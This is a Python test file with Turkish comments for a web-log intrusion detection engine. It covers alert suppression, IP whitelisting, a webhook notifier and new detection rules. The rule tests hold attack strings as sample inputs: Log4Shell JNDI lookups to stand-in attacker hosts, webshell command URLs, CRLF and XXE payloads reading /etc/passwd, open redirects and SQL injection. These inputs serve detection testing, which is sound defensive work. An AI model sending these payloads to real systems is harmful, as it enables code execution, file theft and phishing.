"""
tests/test_new_features.py — Yeni Özellik Testleri
===================================================
Kapsam:
  - Alert Suppression : aynı (IP, rule_id) N dakika içinde tek alert
  - IP Whitelist      : güvenilir IP'ler tespit edilmez
  - Yeni kurallar     : Log4Shell, WebShell, CRLF, XXE, Open Redirect
  - Webhook           : payload formatı, min_severity filtresi
"""

import sys, os, logging
from pathlib import Path
from datetime import timezone

import pandas as pd

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
logging.disable(logging.CRITICAL)

from core.detection_engine import DetectionEngine
from core.notifier import WebhookChannel, AlertMessage


# ── Yardımcı ─────────────────────────────────────────────────

def _row(path="/index.html", ip="1.2.3.4", status=200,
         ua="Mozilla/5.0", ts=None):
    now = ts or pd.Timestamp.now(tz="UTC")
    return {
        "ip": ip, "method": "GET", "path": path,
        "status": status, "size": 100,
        "user_agent": ua, "referer": "-",
        "timestamp": now, "hour": now.hour,
        "is_error": status >= 400, "is_auth_fail": status == 401,
        "full_request": path + " " + ua,
        "time": now.strftime("%d/%b/%Y:%H:%M:%S +0000"),
        "ident": "-", "user": "-",
    }

def _df(*rows):
    return pd.DataFrame(list(rows))

def _engine():
    return DetectionEngine()


# ─────────────────────────────────────────────────────────────
# 1. Alert Suppression
# ─────────────────────────────────────────────────────────────

class TestAlertSuppression:

    def test_same_ip_rule_suppressed_within_window(self):
        """Aynı IP + kural 10 dakika içinde tekrar gelince 1 alert üretilmeli."""
        engine = _engine()
        sqli   = "/page?id=1 UNION SELECT username,password FROM users--"
        base_ts = pd.Timestamp("2026-01-01 12:00:00", tz="UTC")

        rows = [
            _row(path=sqli, ip="5.5.5.5", ts=base_ts + pd.Timedelta(minutes=i))
            for i in range(5)   # 5 kez, her 1 dakikada bir
        ]
        df      = _df(*rows)
        alerts  = engine.analyze(df)
        sqli_hits = alerts[alerts["rule_id"] == "SQLI_001"] if not alerts.empty else pd.DataFrame()

        assert len(sqli_hits) == 1, (
            f"Suppression çalışmıyor: {len(sqli_hits)} alert üretildi, 1 beklendi"
        )

    def test_different_ips_not_suppressed(self):
        """Farklı IP'ler aynı kuralı tetiklerse hepsi alert üretmeli."""
        engine = _engine()
        sqli   = "/page?id=1 UNION SELECT 1--"
        base_ts = pd.Timestamp("2026-01-01 12:00:00", tz="UTC")

        rows = [
            _row(path=sqli, ip=f"10.0.0.{i}", ts=base_ts + pd.Timedelta(seconds=i))
            for i in range(1, 4)
        ]
        alerts = engine.analyze(_df(*rows))
        sqli_hits = alerts[alerts["rule_id"] == "SQLI_001"] if not alerts.empty else pd.DataFrame()
        assert len(sqli_hits) == 3, (
            f"Farklı IP'ler bastırıldı: {len(sqli_hits)}/3 alert geldi"
        )

    def test_after_window_expires_new_alert_allowed(self):
        """Pencere süresinin dışındaki tekrar alert üretmeli."""
        engine = _engine()
        sqli   = "/page?id=1 UNION SELECT 1--"
        ts1    = pd.Timestamp("2026-01-01 12:00:00", tz="UTC")
        ts2    = ts1 + pd.Timedelta(minutes=15)  # 15 dakika sonra (pencere = 10)

        rows = [
            _row(path=sqli, ip="7.7.7.7", ts=ts1),
            _row(path=sqli, ip="7.7.7.7", ts=ts2),
        ]
        alerts    = engine.analyze(_df(*rows))
        sqli_hits = alerts[alerts["rule_id"] == "SQLI_001"] if not alerts.empty else pd.DataFrame()
        assert len(sqli_hits) == 2, (
            f"Pencere dışı alert bastırıldı: {len(sqli_hits)}/2"
        )

    def test_suppression_zero_disables(self):
        """ALERT_SUPPRESS_MIN=0 ise suppression devre dışı, tüm alertler gelir."""
        import core.detection_engine as de_mod
        original = de_mod.ALERT_SUPPRESS_MIN
        de_mod.ALERT_SUPPRESS_MIN = 0
        try:
            engine = _engine()
            sqli   = "/page?id=1 UNION SELECT 1--"
            base   = pd.Timestamp("2026-01-01 12:00:00", tz="UTC")
            rows   = [_row(path=sqli, ip="8.8.8.8", ts=base + pd.Timedelta(minutes=i))
                      for i in range(3)]
            alerts = engine.analyze(_df(*rows))
            sqli_hits = alerts[alerts["rule_id"] == "SQLI_001"] if not alerts.empty else pd.DataFrame()
            assert len(sqli_hits) == 3, f"Suppress=0 iken {len(sqli_hits)}/3 alert geldi"
        finally:
            de_mod.ALERT_SUPPRESS_MIN = original


# ─────────────────────────────────────────────────────────────
# 2. IP Whitelist
# ─────────────────────────────────────────────────────────────

class TestIPWhitelist:

    def _engine_with_whitelist(self, whitelist: str) -> DetectionEngine:
        import core.detection_engine as de_mod
        original = de_mod.TRUSTED_IPS_RAW
        de_mod.TRUSTED_IPS_RAW = whitelist
        engine = DetectionEngine()   # __init__'te parse edilir
        de_mod.TRUSTED_IPS_RAW = original
        return engine

    def test_trusted_ip_produces_no_alert(self):
        """Whitelist'teki IP SQLi yaparsa bile alert üretilmemeli."""
        engine = self._engine_with_whitelist("192.168.1.100")
        sqli   = "/page?id=1 UNION SELECT username,password--"
        alerts = engine.analyze(_df(_row(path=sqli, ip="192.168.1.100")))
        rule_alerts = alerts[~alerts["rule_id"].str.startswith("ML")] if not alerts.empty else alerts
        assert rule_alerts.empty, f"Whitelist IP için alert üretildi: {rule_alerts['rule_id'].tolist()}"

    def test_non_trusted_ip_still_detected(self):
        """Whitelist dışındaki IP normal tespit edilmeli."""
        engine = self._engine_with_whitelist("192.168.1.100")
        sqli   = "/page?id=1 UNION SELECT username,password--"
        alerts = engine.analyze(_df(_row(path=sqli, ip="5.5.5.5")))
        assert not alerts.empty, "Whitelist dışı IP tespit edilmedi"

    def test_cidr_whitelist(self):
        """CIDR aralığındaki herhangi bir IP whitelist'te sayılmalı."""
        engine = self._engine_with_whitelist("10.0.0.0/8")
        sqli   = "/page?id=1 UNION SELECT 1--"
        # 10.0.1.55 ağ içinde
        alerts = engine.analyze(_df(_row(path=sqli, ip="10.0.1.55")))
        rule_alerts = alerts[~alerts["rule_id"].str.startswith("ML")] if not alerts.empty else alerts
        assert rule_alerts.empty, "CIDR whitelist çalışmıyor"

    def test_empty_whitelist_detects_all(self):
        """Boş whitelist hiçbir IP'yi bastırmamalı."""
        engine = self._engine_with_whitelist("")
        sqli   = "/page?id=1 UNION SELECT 1--"
        alerts = engine.analyze(_df(_row(path=sqli, ip="1.2.3.4")))
        assert not alerts.empty, "Boş whitelist ile alert üretilmedi"


# ─────────────────────────────────────────────────────────────
# 3. Yeni Saldırı Kuralları
# ─────────────────────────────────────────────────────────────

class TestNewAttackRules:

    def _hits(self, path, ua="Mozilla/5.0", rule_prefix=None):
        engine = _engine()
        alerts = engine.analyze(_df(_row(path=path, ua=ua)))
        if alerts.empty:
            return []
        ids = alerts["rule_id"].tolist()
        if rule_prefix:
            return [r for r in ids if r.startswith(rule_prefix)]
        return ids

    def test_log4shell_jndi_ldap(self):
        p = "/search?q=${jndi:ldap://attacker.com/exploit}"
        assert self._hits(p, rule_prefix="LOG4J"), "Log4Shell JNDI LDAP tespiti başarısız"

    def test_log4shell_jndi_dns(self):
        p = "/api?x=${jndi:dns://evil.com/a}"
        assert self._hits(p, rule_prefix="LOG4J"), "Log4Shell JNDI DNS tespiti başarısız"

    def test_log4shell_url_encoded(self):
        p = "/api?x=%24%7bjndi:ldap://attacker.com%7d"
        assert self._hits(p, rule_prefix="LOG4J"), "Log4Shell URL-encoded tespiti başarısız"

    def test_webshell_php_cmd(self):
        p = "/uploads/shell.php?cmd=whoami"
        assert self._hits(p, rule_prefix="WEBSHELL"), "WebShell php?cmd tespiti başarısız"

    def test_webshell_asp_exec(self):
        p = "/admin/upload.asp?exec=dir"
        assert self._hits(p, rule_prefix="WEBSHELL"), "WebShell asp?exec tespiti başarısız"

    def test_crlf_injection(self):
        p = "/redirect?url=http://example.com%0d%0aSet-Cookie:session=evil"
        assert self._hits(p, rule_prefix="CRLF"), "CRLF injection tespiti başarısız"

    def test_xxe_doctype_file(self):
        p = '/api/parse?xml=<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        assert self._hits(p, rule_prefix="XXE"), "XXE doctype+file tespiti başarısız"

    def test_open_redirect_http(self):
        p = "/login?redirect=http://evil.com/phishing"
        assert self._hits(p, rule_prefix="REDIRECT"), "Open Redirect tespiti başarısız"

    def test_open_redirect_return_url(self):
        p = "/logout?return_url=https://phishing.site/steal"
        assert self._hits(p, rule_prefix="REDIRECT"), "Open Redirect return_url tespiti başarısız"

    def test_open_redirect_internal_not_flagged(self):
        """İç ağa yönlendirme (10.x, 192.168.x) alarm üretmemeli."""
        engine = _engine()
        p      = "/api?redirect=http://192.168.1.10/dashboard"
        alerts = engine.analyze(_df(_row(path=p)))
        redirect_hits = (
            alerts[alerts["rule_id"].str.startswith("REDIRECT")]
            if not alerts.empty else pd.DataFrame()
        )
        assert redirect_hits.empty, "İç ağ redirect yanlış alarm verdi"

    def test_total_rules_count(self):
        """attack_patterns.json'da en az 15 kural olmalı."""
        import json
        pfile = ROOT / "data" / "attack_patterns.json"
        with open(pfile) as f:
            data = json.load(f)
        assert len(data["patterns"]) >= 15, (
            f"Beklenen >=15 kural, mevcut: {len(data['patterns'])}"
        )


# ─────────────────────────────────────────────────────────────
# 4. Webhook Channel
# ─────────────────────────────────────────────────────────────

class TestWebhookChannel:

    def _alert_df(self, severity="critical"):
        return pd.DataFrame([{
            "timestamp":   pd.Timestamp.now(tz="UTC"),
            "source_ip":   "1.2.3.4",
            "attack_type": "SQL Injection",
            "severity":    severity,
            "rule_id":     "SQLI_001",
            "description": "Test açıklaması",
            "evidence":    "/page?id=1 UNION SELECT *",
        }])

    def test_not_configured_without_url(self):
        """WEBHOOK_URL boşsa is_configured() False dönmeli."""
        ch = WebhookChannel.__new__(WebhookChannel)
        ch._url          = ""
        ch._min_severity = "high"
        ch._timeout      = 10
        assert not ch.is_configured()

    def test_configured_with_url(self):
        ch = WebhookChannel.__new__(WebhookChannel)
        ch._url          = "https://discord.com/api/webhooks/123/abc"
        ch._min_severity = "high"
        ch._timeout      = 10
        assert ch.is_configured()

    def test_payload_has_required_keys(self):
        """Discord embed payload'ında gerekli anahtarlar olmalı."""
        ch = WebhookChannel.__new__(WebhookChannel)
        ch._url          = "https://example.com/webhook"
        ch._min_severity = "low"
        ch._timeout      = 10

        df  = self._alert_df()
        msg = AlertMessage(df)
        payload = ch._build_payload(df, df.iloc[0], "critical")

        assert "embeds"      in payload, "embeds anahtarı eksik"
        assert "text"        in payload, "text anahtarı eksik"
        assert len(payload["embeds"]) > 0

    def test_payload_color_critical(self):
        """Critical severity kırmızı renk (#FF3A5C) almalı."""
        ch = WebhookChannel.__new__(WebhookChannel)
        ch._url = "x"; ch._min_severity = "low"; ch._timeout = 10

        df      = self._alert_df("critical")
        payload = ch._build_payload(df, df.iloc[0], "critical")
        assert payload["embeds"][0]["color"] == 0xFF3A5C

    def test_min_severity_filters_low(self):
        """WEBHOOK_MIN_SEVERITY=high iken low alert gönderilmemeli."""
        sent_payloads = []

        import unittest.mock as mock
        ch = WebhookChannel.__new__(WebhookChannel)
        ch._url          = "https://example.com"
        ch._min_severity = "high"
        ch._timeout      = 10

        df  = self._alert_df("low")
        msg = AlertMessage(df)

        with mock.patch("requests.post") as mock_post:
            result = ch.send(msg)

        # Filtrelenip gönderilmemeli — ama hata da değil (True döner)
        assert result is True
        mock_post.assert_not_called()

    def test_send_calls_post_when_configured(self):
        """URL varsa ve severity eşleşirse requests.post çağrılmalı."""
        import unittest.mock as mock

        ch = WebhookChannel.__new__(WebhookChannel)
        ch._url          = "https://hooks.slack.com/services/test"
        ch._min_severity = "low"
        ch._timeout      = 10

        df  = self._alert_df("critical")
        msg = AlertMessage(df)

        mock_resp = mock.MagicMock()
        mock_resp.status_code = 200

        with mock.patch("requests.post", return_value=mock_resp) as mock_post:
            result = ch.send(msg)

        assert result is True
        mock_post.assert_called_once()
        call_kwargs = mock_post.call_args
        assert call_kwargs[0][0] == ch._url  # URL doğru

    def test_send_returns_false_on_http_error(self):
        """HTTP 4xx/5xx dönerse send() False döndürmeli."""
        import unittest.mock as mock

        ch = WebhookChannel.__new__(WebhookChannel)
        ch._url = "https://example.com"; ch._min_severity = "low"; ch._timeout = 10

        mock_resp = mock.MagicMock()
        mock_resp.status_code = 403
        mock_resp.text = "Forbidden"

        df  = self._alert_df("critical")
        msg = AlertMessage(df)

        with mock.patch("requests.post", return_value=mock_resp):
            result = ch.send(msg)

        assert result is False


# ─────────────────────────────────────────────────────────────
# Runner
# ─────────────────────────────────────────────────────────────

if __name__ == "__main__":
    passed = 0; failed = 0

    def run(name, fn):
        global passed, failed
        try:
            fn()
            print(f"  ✅ {name}")
            passed += 1
        except Exception as e:
            print(f"  ❌ {name}: {e}")
            failed += 1

    print("\n-- TestAlertSuppression ------------------------------")
    ts = TestAlertSuppression()
    run("same_ip_rule_suppressed",          ts.test_same_ip_rule_suppressed_within_window)
    run("different_ips_not_suppressed",     ts.test_different_ips_not_suppressed)
    run("after_window_expires_new_alert",   ts.test_after_window_expires_new_alert_allowed)
    run("suppression_zero_disables",        ts.test_suppression_zero_disables)

    print("\n-- TestIPWhitelist -----------------------------------")
    tw = TestIPWhitelist()
    run("trusted_ip_no_alert",              tw.test_trusted_ip_produces_no_alert)
    run("non_trusted_ip_detected",          tw.test_non_trusted_ip_still_detected)
    run("cidr_whitelist",                   tw.test_cidr_whitelist)
    run("empty_whitelist_detects_all",      tw.test_empty_whitelist_detects_all)

    print("\n-- TestNewAttackRules --------------------------------")
    tn = TestNewAttackRules()
    run("log4shell_jndi_ldap",              tn.test_log4shell_jndi_ldap)
    run("log4shell_jndi_dns",               tn.test_log4shell_jndi_dns)
    run("log4shell_url_encoded",            tn.test_log4shell_url_encoded)
    run("webshell_php_cmd",                 tn.test_webshell_php_cmd)
    run("webshell_asp_exec",                tn.test_webshell_asp_exec)
    run("crlf_injection",                   tn.test_crlf_injection)
    run("xxe_doctype_file",                 tn.test_xxe_doctype_file)
    run("open_redirect_http",               tn.test_open_redirect_http)
    run("open_redirect_return_url",         tn.test_open_redirect_return_url)
    run("open_redirect_internal_ok",        tn.test_open_redirect_internal_not_flagged)
    run("total_rules_count_15",             tn.test_total_rules_count)

    print("\n-- TestWebhookChannel --------------------------------")
    twh = TestWebhookChannel()
    run("not_configured_without_url",       twh.test_not_configured_without_url)
    run("configured_with_url",              twh.test_configured_with_url)
    run("payload_has_required_keys",        twh.test_payload_has_required_keys)
    run("payload_color_critical",           twh.test_payload_color_critical)
    run("min_severity_filters_low",         twh.test_min_severity_filters_low)
    run("send_calls_post_when_configured",  twh.test_send_calls_post_when_configured)
    run("send_returns_false_on_http_error", twh.test_send_returns_false_on_http_error)

    print(f"""
==========================================
  Gecen     : {passed}
  Basarisiz : {failed}
  Toplam    : {passed + failed}
==========================================""")

    import sys
    sys.exit(0 if failed == 0 else 1)
